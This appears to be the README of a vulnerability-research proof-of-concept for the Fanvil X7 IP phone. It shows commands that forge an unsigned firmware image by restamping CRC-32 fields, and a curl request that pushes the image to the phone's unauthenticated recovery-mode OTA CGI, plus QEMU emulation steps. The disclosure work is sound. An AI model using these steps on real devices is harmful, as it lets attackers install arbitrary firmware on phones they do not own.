# PoC — Fanvil X7, firmware B10-17 (recovery-mode OTA CGI without authentication, unsigned images)

All work happens inside one scratch directory (default `../_work`, deleted afterwards); the firmware file
is only read. Nothing here was run against a physical device.

## 1. Forge an image (no key, no vendor tooling)

```sh
FW=x7-6926-P0.18.21-2.0.5-3845T2020-05-09-20.38.45.z
python3 poc/zforge.py info  "$FW"                                   # parse + verify all CRC-32 fields
python3 poc/zforge.py forge "$FW" forged.z                          # marker into the rootfs payload, CRC-32 restamped
python3 poc/zforge.py inner forged.z forged_inner.bin              # drop the 0x60 wrapper (no product id at all)
```

`forge` first asserts that restamping the untouched vendor image reproduces it byte for byte.

## 2. Real device in recovery mode (3-second key press at power-on, then 192.168.1.179:8080)

```sh
curl -s -F "filename=@forged.z;type=application/octet-stream" \
  "http://192.168.1.179:8080/cgi-bin/ota-upgrade-cgi?page=upgrade_and_reboot&action=submit&name=not_match"
```

## 3. Full-system QEMU (Level 1) — what the report shows

```sh
poc/extract_rootfs.sh "$FW" _work/fs            # UBIFS rootfs -> _work/fs/fs/4294967295/rootfs (ubireader)
poc/run_fullsystem.sh _work/fs/fs/4294967295/rootfs "$FW" _work/vm _work/run
```

Builds an initramfs from the unmodified vendor rootfs plus a lab overlay (`lab-init`, `S034lab-post`,
tmpfs for `/nvdata` and `/userdata`, four virtio-net modules), boots it with `qemu-system-arm -M virt`
(Debian `vmlinuz-6.1.0-50-armmp`), waits for the vendor `httpd -h /webroot -p 8080`, sends the requests of
`plan_fullsystem.json` (`vm_poc.py`), types `console_cmds.txt` on the serial console and terminates the VM.
Outputs: `_work/run/transcript.txt`, `result.json`, `console.log`, `<n>_<name>.http`.

## 4. qemu-user (Level 2) — vendor CGI and vendor CRC functions on the host

```sh
poc/run_qemu_user.sh _work/fs/fs/4294967295/rootfs "$FW" _work/l2
```

Forges the test images, then runs the unmodified `webroot/cgi-bin/ota-upgrade-cgi` under `qemu-arm` inside
a `bwrap` jail (`l2_cgi.sh`), once with a lab partition table bound to `/dev/mtd0`, and finally `crc_gate`
(`crc_gate.c`, built with `clang -fuse-ld=lld` against the firmware's own `libota.so`). Output:
`_work/l2/transcript.txt`.

## Files

| File | Purpose |
|---|---|
| `zforge.py` | container parser / forger (info, forge, inner, restamp) |
| `extract_rootfs.sh`, `unpack.py` | UBIFS extraction that keeps the execute bits |
| `run_fullsystem.sh`, `vm_poc.py`, `mkinitramfs.py`, `lab-init`, `S034lab-post`, `observe`, `plan_fullsystem.json`, `console_cmds.txt`, `make_transcript.py` | Level 1 |
| `run_qemu_user.sh`, `l2_cgi.sh`, `crc_gate.c` | Level 2 |
| `make_shots.py` | renders `../image/*.png` from the vendor files and the transcripts |
| `evidence/` | captures of the runs used in the report (`fullsystem/`, `qemu-user/`), static listings (`static/`), screenshot sources (`shots/`) |

Requirements on the server: `~/.conda/envs/iotverify` (ubireader), `qemu-system-arm`, `qemu-arm`, `bwrap`,
`clang` + `lld`, `llvm-objdump`, `~/datasets/kernels/arm_virt` (`vmlinuz-6.1.0-50-armmp`, `modules/*.ko`),
`python3` (standard library only) and `tools/shot/shot.py` for the screenshots.
